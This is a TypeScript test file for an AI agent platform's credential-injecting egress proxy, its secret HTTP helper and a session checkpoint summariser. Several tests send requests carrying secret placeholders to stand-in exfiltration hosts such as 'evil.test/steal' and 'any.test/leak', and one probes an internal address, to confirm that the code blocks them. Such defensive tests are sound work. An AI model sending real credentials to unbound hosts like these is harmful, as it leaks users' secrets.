import assert from 'node:assert/strict';
import http from 'node:http';
import { describe, it } from 'node:test';
import { buildStructuralCheckpoint } from '../src/agent/context.js';
import { executeSecretHttp } from '../src/lib/secret-http.js';
// @ts-expect-error sandbox/egress-proxy.mjs is plain ESM
import { createEgressProxy } from '../../../sandbox/egress-proxy.mjs';

function startEchoServer(): Promise<{
  server: http.Server;
  port: number;
  received: { path: string; host?: string; auth?: string; body: string }[];
}> {
  const received: { path: string; host?: string; auth?: string; body: string }[] = [];
  const server = http.createServer((req, res) => {
    let body = '';
    req.setEncoding('utf8');
    req.on('data', (c) => (body += c));
    req.on('end', () => {
      received.push({ path: req.url ?? '/', host: req.headers.host, auth: req.headers.authorization, body });
      res.writeHead(200, { 'content-type': 'application/json' });
      res.end(
        JSON.stringify({
          ok: true,
          echoedAuth: req.headers.authorization ?? null,
          echoedPath: req.url ?? '/',
          echoedBody: body,
        }),
      );
    });
  });
  return new Promise((resolve) => {
    server.listen(0, '127.0.0.1', () => {
      const addr = server.address() as { port: number };
      resolve({ server, port: addr.port, received });
    });
  });
}

describe('Managed Agents 加固：零暴露凭据代理 + 结构化检查点', () => {
  it('egress-proxy：绑定域名注入真实凭据、未绑定域名 403 拦截、envFor 按需暴露网关环境变量', async (t) => {
    const upstream = await startEchoServer();
    const proxy = createEgressProxy({
      secret: 'unit-test-secret',
      blockPrivate: false,
      lookup: async () => [{ address: '127.0.0.1', family: 4 }],
    });
    const proxyPort = await new Promise<number>((resolve) => {
      proxy.server.listen(0, '127.0.0.1', () => resolve((proxy.server.address() as { port: number }).port));
    });
    t.after(() => {
      upstream.server.close();
      proxy.server.close();
    });

    const tag = 'run_test~1';
    const placeholder = 'NIUMA_SECRET_REF_opaque123';
    const realValue = 'sk-real-proxy-secret-9988';
    proxy.setPolicy(tag, ['api.good.test', 'evil.test'], [
      { placeholder, value: realValue, hosts: ['api.good.test'] },
    ]);
    const plainEnv = proxy.envFor(tag, proxyPort);
    assert.equal(plainEnv.OPENBOT_HTTPS_GATEWAY, undefined);
    const gwEnv = proxy.envFor(tag, proxyPort, { hasSecretRules: true });
    assert.equal(gwEnv.OPENBOT_HTTPS_GATEWAY, `http://127.0.0.1:${proxyPort}/__https`);
    assert.match(gwEnv.OPENBOT_PROXY_AUTH, /^Basic /);

    const sendViaProxy = (targetUrl: string) =>
      new Promise<{ status: number; body: string }>((resolve, reject) => {
        const req = http.request(
          {
            host: '127.0.0.1',
            port: proxyPort,
            method: 'GET',
            path: targetUrl,
            headers: {
              'x-openbot-proxy-auth': gwEnv.OPENBOT_PROXY_AUTH,
              authorization: `Bearer ${placeholder}`,
            },
          },
          (res) => {
            let body = '';
            res.setEncoding('utf8');
            res.on('data', (c) => (body += c));
            res.on('end', () => resolve({ status: res.statusCode ?? 0, body }));
          },
        );
        req.on('error', reject);
        req.end();
      });

    // 1. 绑定域名：上游收到注入后的真实凭据，且代理把上游回显的凭据脱敏为 ***
    const good = await sendViaProxy(`http://api.good.test:${upstream.port}/v1/data`);
    assert.equal(good.status, 200);
    assert.equal(upstream.received.at(-1)?.auth, `Bearer ${realValue}`);
    assert.ok(!good.body.includes(realValue), '代理响应体不得把明文凭据回传给沙箱');
    assert.match(good.body, /\*\*\*/);

    // 2. 未绑定域名：代理直接 403 拦截，上游完全收不到请求
    const countBefore = upstream.received.length;
    const bad = await sendViaProxy(`http://evil.test:${upstream.port}/steal`);
    assert.equal(bad.status, 403);
    assert.equal(upstream.received.length, countBefore);
  });

  it('executeSecretHttp：单次 DNS 绑定 IP 防重绑定、审计仅在放行后写入、支持 Header/Query/Body 注入与回显脱敏', async (t) => {
    const upstream = await startEchoServer();
    t.after(() => upstream.server.close());
    const realSecret = 'sk-host/secret+776655';
    const auditLog: string[] = [];
    const resolveSecret = async (name: string) =>
      name === 'API_KEY' ? { id: 'sec_1', value: realSecret, domains: ['api.allowed.test'] } : null;

    // 1. SSRF 保护：blockPrivate=true 拦截 127.0.0.1，且不写审计
    const ssrf = await executeSecretHttp({
      url: `http://127.0.0.1:${upstream.port}/secret`,
      allowHosts: ['*'],
      resolveSecret,
      onSecretUsed: async (n) => { auditLog.push(n); },
      blockPrivate: true,
    });
    assert.match(String(ssrf.error), /内网地址/);
    assert.equal(auditLog.length, 0);

    // 2. 凭据绑定域名不匹配：直接拦截，且不写审计
    const wrongDomain = await executeSecretHttp({
      url: `http://other.test:${upstream.port}/steal`,
      headers: { Authorization: 'Bearer {{secret:API_KEY}}' },
      allowHosts: ['*'],
      resolveSecret,
      onSecretUsed: async (n) => { auditLog.push(n); },
      blockPrivate: false,
    });
    assert.match(String(wrongDomain.error), /仅绑定域名/);
    assert.equal(auditLog.length, 0, '被拦截请求不能产生凭据使用审计');

    // 2.5 未绑定域名的凭据在 allowHosts=['*'] 全开放模式下拦截，防止外泄
    const unboundBlocked = await executeSecretHttp({
      url: `http://any.test:${upstream.port}/leak`,
      headers: { Authorization: 'Bearer {{secret:UNBOUND}}' },
      allowHosts: ['*'],
      resolveSecret: async () => ({ id: 'sec_2', value: realSecret, domains: null }),
      onSecretUsed: async (n) => { auditLog.push(n); },
      blockPrivate: false,
    });
    assert.match(String(unboundBlocked.error), /未绑定域名/);
    assert.equal(auditLog.length, 0);

    // 3. 单次 DNS 解析绑定 IP（防 DNS Rebinding）+ Header/Query/Body 全注入 + 强制 identity + 明文与 URL 编码回显均脱敏
    let lookupCalls = 0;
    const ok = await executeSecretHttp({
      url: `http://api.allowed.test:${upstream.port}/ok?token={{secret:API_KEY}}`,
      method: 'POST',
      headers: { Authorization: 'Bearer {{secret:API_KEY}}', 'Content-Type': 'application/json', 'Accept-Encoding': 'gzip, br' },
      body: JSON.stringify({ key: '{{secret:API_KEY}}' }),
      allowHosts: ['api.allowed.test'],
      resolveSecret,
      onSecretUsed: async (n) => { auditLog.push(n); },
      blockPrivate: false,
      lookup: async () => {
        lookupCalls++;
        if (lookupCalls > 1) throw new Error('不应该发生二次 DNS 解析');
        return [{ address: '127.0.0.1', family: 4 }];
      },
    });
    assert.equal(ok.status, 200);
    assert.equal(lookupCalls, 1, '必须仅做一次 DNS 解析并绑定 IP 直连');
    assert.deepEqual(auditLog, ['API_KEY'], '放行后精确写入一次审计');
    const last = upstream.received.at(-1)!;
    assert.equal(last.host, `api.allowed.test:${upstream.port}`);
    assert.equal(last.auth, `Bearer ${realSecret}`);
    assert.equal(last.path, `/ok?token=${encodeURIComponent(realSecret)}`);
    assert.equal(last.body, JSON.stringify({ key: realSecret }));
    assert.ok(!String(ok.body).includes(realSecret), '响应中不得出现明文凭据');
    assert.ok(!String(ok.body).includes(encodeURIComponent(realSecret)), '响应中不得出现 URL 编码后的凭据');
    assert.match(String(ok.body), /\*\*\*/);
  });

  it('buildStructuralCheckpoint：零模型成本提炼长会话指令、尾段实质结论与产物路径', () => {
    const names = new Map([['b1', 'Chief'], ['b2', '剪辑']]);
    const longFiller = '好的，我先来排查一下时间轴和音频轨道的参数设置，看看是不是素材采样率不一致或者编码器默认参数引起的，这一段是超过两百字的过程铺垫。'.repeat(2);
    const rows: any[] = [
      { role: 'user', seq: 1, authorBotId: null, content: { role: 'user', content: '@剪辑 修复 16 秒卡顿并导出 /workspace/tech-shorts/final.mp4' } },
      {
        role: 'assistant',
        seq: 2,
        authorBotId: 'b2',
        content: {
          role: 'assistant',
          content: [{ type: 'text', text: `${longFiller}\n\n最终结论：已消除 16 秒处 0.8s 静音卡顿并导出 /workspace/tech-shorts/final.mp4。` }],
        },
      },
      { role: 'assistant', seq: 3, authorBotId: 'b1', content: { role: 'assistant', content: [{ type: 'text', text: '终审通过，准备发布。' }] } },
    ];
    const cp = buildStructuralCheckpoint(rows, '更早目标：每日短视频开工', names);
    assert.match(cp, /更早阶段摘要/);
    assert.match(cp, /16 秒卡顿/);
    assert.match(cp, /\[剪辑\] 最终结论：已消除 16 秒处 0\.8s 静音卡顿/);
    assert.match(cp, /\/workspace\/tech-shorts\/final\.mp4/);
  });
});
